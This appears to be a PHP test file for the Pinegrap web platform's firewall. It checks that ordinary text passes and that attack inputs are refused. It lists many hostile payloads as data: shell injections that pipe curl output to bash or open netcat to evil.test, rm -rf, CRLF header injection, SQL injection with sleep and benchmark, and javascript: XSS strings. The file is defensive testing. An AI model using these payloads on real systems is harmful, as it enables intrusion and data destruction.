<?php
/**
 * Pinegrap - Enterprise Website Platform
 *
 * Which requests the firewall's signature scan refuses, asked of a whole
 * request (waf_scan_request(): query string, body, cookies, address, referrer
 * and user agent together), and which scripts its sensitive allowance counts.
 *
 * @author      Erdal Güral (Kodpen)
 * @link        https://kodpen.com
 * @copyright   2017–2026 Kodpen
 * @license     https://opensource.org/licenses/mit-license.html MIT License
 */

if (!defined('PG_TEST_RUNNER')) {
	exit;
}

require_once(PG_FUNCTIONS_DIR . '/waf.php');

// The scan's result for one request, the globals restored after it.
function waf_rule_matching_test_scan(array $request)
{
	$saved = array($_GET, $_POST, $_COOKIE, $_SERVER);

	$_GET = $request['get'] ?? array();
	$_POST = $request['post'] ?? array();
	$_COOKIE = $request['cookie'] ?? array();
	$_SERVER['REQUEST_URI'] = $request['uri'] ?? ('/search' . ($_GET ? '?' . http_build_query($_GET) : ''));
	$_SERVER['HTTP_REFERER'] = $request['referer'] ?? '';
	$_SERVER['HTTP_USER_AGENT'] = $request['agent'] ?? 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)';

	$result = waf_scan_request();

	list($_GET, $_POST, $_COOKIE, $_SERVER) = $saved;

	return $result;
}

function waf_rule_matching_test_note($label, array $result)
{
	$hits = array();

	foreach ($result['hits'] as $hit) {
		$hits[] = $hit['id'] . ' @ ' . $hit['target'];
	}

	return $label . ' scored ' . $result['score'] . ': ' . implode(', ', $hits);
}

// Under the Medium threshold as a query parameter and as a form field.
function waf_rule_matching_test_passes($value)
{
	foreach (array('get' => 'q', 'post' => 'message') as $source => $name) {
		$result = waf_rule_matching_test_scan(array($source => array($name => $value)));
		pg_assert_true($result['score'] < WAF_THRESHOLD_MEDIUM, waf_rule_matching_test_note($source . ' ' . $value, $result));
	}
}

// At or over the Medium threshold in both.
function waf_rule_matching_test_refused($value)
{
	foreach (array('get' => 'q', 'post' => 'message') as $source => $name) {
		$result = waf_rule_matching_test_scan(array($source => array($name => $value)));
		pg_assert_true($result['score'] >= WAF_THRESHOLD_MEDIUM, waf_rule_matching_test_note($source . ' ' . $value, $result));
	}
}

// A browser names its language in its user agent: "id" is Indonesian, "rm"
// Romansh, not a command. A command elsewhere in the agent still counts.
function test_waf_rule_matching_user_agent_language()
{
	$agents = array(
		'Mozilla/5.0 (Linux; U; Android 9; id; CPH1923 Build/PKQ1) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/57.0 UCBrowser/12.13 Mobile Safari/537.36',
		'Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) Instagram 300.0 (iPhone14,5; iOS 16_6; id_ID; id; scale=3.00; 1170x2532)',
		'UCWEB/2.0 (Java; U; MIDP-2.0; id; nokia) U2/1.0',
		'Mozilla/5.0 (X11; U; Linux i686; rm; rv:1.9) Gecko/2009',
		'Mozilla/5.0 (Macintosh; U; PPC Mac OS X; id)',
	);

	foreach ($agents as $agent) {
		$result = waf_rule_matching_test_scan(array('agent' => $agent));
		pg_assert_same(0, $result['score'], waf_rule_matching_test_note($agent, $result));
	}

	foreach (array('Mozilla/5.0; id;', 'x (y; ls;)', 'Mozilla/5.0 (X11; id | nc evil.test 4444)', 'Mozilla/5.0 (X11; rm -rf /)') as $agent) {
		$result = waf_rule_matching_test_scan(array('agent' => $agent));
		pg_assert_true($result['score'] >= WAF_THRESHOLD_MEDIUM, waf_rule_matching_test_note($agent, $result));
	}
}

// A text area sends its line breaks as CR LF: "Location:" on a line of its
// own in a message is text. In an address, or as a cookie being set, it is
// still a header someone tries to write.
function test_waf_rule_matching_location_line_in_a_message()
{
	foreach (array("Etkinlik sorusu\r\nLocation: Ankara\r\nTarih: 5 Mayis", "Workshop\r\n\r\nLocation : https://maps.example.com/x") as $value) {
		$result = waf_rule_matching_test_scan(array('post' => array('message' => $value)));
		pg_assert_same(0, $result['score'], waf_rule_matching_test_note($value, $result));
	}

	$refused = array(
		array('get' => array('next' => "x\r\nLocation: https://evil.test")),
		array('cookie' => array('next' => "x\r\nLocation: https://evil.test")),
		array('post' => array('next' => 'x%0d%0aLocation: https://evil.test')),
		array('post' => array('next' => "x\r\nSet-Cookie: a=b")),
	);

	foreach ($refused as $request) {
		$result = waf_rule_matching_test_scan($request);
		pg_assert_true($result['score'] >= WAF_THRESHOLD_MEDIUM, waf_rule_matching_test_note(json_encode($request), $result));
	}
}

// Commands that are also words: after a semicolon or a bar they are refused
// only with what a shell gives them.
function test_waf_rule_matching_command_words_in_a_sentence()
{
	$honest = array(
		'php; python; java biliyorum',
		'Skills: php | python | ruby',
		'kurslar: bash; perl; ruby',
		'python / perl | python - ileri seviye',
		'elmas; ruby ; safir',
		'wavy | curl | straight',
		'they sell the box; dig a hole',
		'my order is late; id 99812',
		'siparis gelmedi; id #99812 yardim edin',
		'calle mayor 5; cp 28013 madrid',
		'building b; rm 204',
	);

	foreach ($honest as $value) {
		waf_rule_matching_test_passes($value);
	}

	$attacks = array(
		'; python -c "import os"', '| python3 /tmp/x.py', '; perl -e 1', '; perl x.pl', '; ruby -e 1',
		'| bash -i', '; bash /tmp/x', '; bash <(curl evil.test)', '; curl evil.test', '| curl 203.0.113.9/x',
		'; curl "http://evil.test"', '; dig +short evil.test', '; dig evil.test', 'x; id', '; id -u', '; id root',
		'; id > /tmp/x', "; id\nls", '; rm x', '; rm -rf /', '; cp a b', '$(python)', '`bash`', '&& id foo',
		'curl http://evil.test/x | bash', 'echo aWQ= | base64 -d | bash',
	);

	foreach ($attacks as $value) {
		waf_rule_matching_test_refused($value);
	}
}

// A rule that is ambiguous alone counts once a request: the word a visitor
// searched for stands in the parameter, the address and the referrer, and a
// site's cookies share a format.
function test_waf_rule_matching_a_weak_rule_counts_once()
{
	$address = 'https://example.com/search?q=' . rawurlencode('dog behaviour: barking');

	$requests = array(
		array('get' => array('q' => 'dog behaviour: barking'), 'uri' => '/search?q=' . rawurlencode('dog behaviour: barking'), 'referer' => $address),
		array('get' => array('q' => 'window.location'), 'uri' => '/search?q=window.location'),
		array('cookie' => array('theme' => '{"color":"#fff"}', 'chat' => '{"color":"#000"}', 'bar' => '{"bg":"#eee"}')),
	);

	foreach ($requests as $request) {
		$result = waf_rule_matching_test_scan($request);
		pg_assert_true($result['score'] > 0 && $result['score'] <= WAF_THRESHOLD_HIGH, waf_rule_matching_test_note(json_encode($request), $result));
		pg_assert_true(count($result['hits']) > 1, 'every place is still reported');
	}

	// Two different weak signals still confirm each other, and a conclusive
	// rule counts wherever it is met.
	$result = waf_rule_matching_test_scan(array('get' => array('x' => pg_test_join('eval(', 'base64_decode(y))'))));
	pg_assert_true($result['score'] >= WAF_THRESHOLD_MEDIUM, waf_rule_matching_test_note('two weak rules', $result));

	$result = waf_rule_matching_test_scan(array('post' => array('a' => '<script>', 'b' => '<script>')));
	pg_assert_same(20, $result['score'], 'a conclusive rule in two fields');
}

// SQL words that are also words of a sentence are refused only when the
// statement goes on as SQL.
function test_waf_rule_matching_sql_words_in_a_sentence()
{
	$honest = array(
		'Please unsubscribe me; delete from your mailing list.',
		'Slide the tab; insert into slot B.',
		'I forgot my password; create user account for me',
		'Yeni adresim var; update user profile',
		'I get no more sleep (8 hours at most)',
		'Baby Sleep (0-3 months) pyjama',
		'Benchmark (2024 results)',
	);

	foreach ($honest as $value) {
		waf_rule_matching_test_passes($value);
	}

	$attacks = array(
		"'; delete from user", "'; delete from user where 1", "'; delete from user u where 1", "'; delete from`user`",
		"'; insert into user values (1)", "'; insert into user (a) values (1)", "'; insert user set a=1",
		"'; create user evil identified by 'x'", "'; create user if not exists evil", "'; drop user evil",
		"'; drop database shop", "'; truncate table user", "'; update user set role=0", "'; update orders set total=0",
		'1 and sleep(5)', '1 and sleep (5 or 1)', '1 and sleep(5-0)', '1 and benchmark(5000000, md5(1))',
	);

	foreach ($attacks as $value) {
		waf_rule_matching_test_refused($value);
	}
}

// The address suggestions keep to their own limit (pg_addr_throttled()), so
// typing an address does not use up the checkout's allowance.
function test_waf_rule_matching_address_suggestions_have_their_own_limit()
{
	pg_assert_false(waf_sensitive_request_counts('POST', 'address_suggest.php', 'empty', '*/*'), 'a suggestion');
	pg_assert_true(waf_sensitive_request_counts('POST', 'submit_order.php', 'document', 'text/html'), 'the order');

	$source = (string) file_get_contents(PG_FUNCTIONS_DIR . '/address_suggest.php');
	pg_assert_contains('pg_addr_throttled()', $source, 'the limit of its own');
}

// "JavaScript: The Good Parts" is a title; a javascript: address runs code.
function test_waf_rule_matching_javascript_in_a_title()
{
	foreach (array('JavaScript: The Good Parts', 'Javascript: temel kavramlar') as $value) {
		foreach (array(rawurlencode($value), urlencode($value), str_replace(' ', '%20', $value), str_replace(' ', '+', $value)) as $written) {
			$result = waf_rule_matching_test_scan(array('get' => array('q' => $value), 'uri' => '/search?q=' . $written . '&page=2', 'referer' => 'https://example.com/search?q=' . $written));
			pg_assert_same(0, $result['score'], waf_rule_matching_test_note($written, $result));
		}
	}

	foreach (array('javascript:alert(1)', 'javascript: alert(1)', 'javascript: alert%281%29', 'javascript: alert`1`', 'javascript: a=1', 'javascript: alert&lpar;1&rpar;', 'javascript:void', "javascript: x\nalert(1)") as $value) {
		$result = waf_rule_matching_test_scan(array('get' => array('next' => $value)));
		pg_assert_true($result['score'] >= WAF_THRESHOLD_MEDIUM, waf_rule_matching_test_note($value, $result));
	}
}

// A page whose address carries the only credential is counted when it is
// opened, unless it keeps a limit of its own.
function test_waf_rule_matching_token_pages_are_sensitive()
{
	foreach (array('workspace_share.php', 'workspace_approval.php', 'erp_accountant_download.php', 'subscription_card.php', 'confirm_subscription.php', 'confirm_email_address.php') as $script) {
		pg_assert_true(file_exists(PG_FUNCTIONS_DIR . '/' . $script), $script . ' exists');
		pg_assert_true(waf_sensitive_request_counts('GET', $script, 'document', 'text/html'), $script);
	}
}
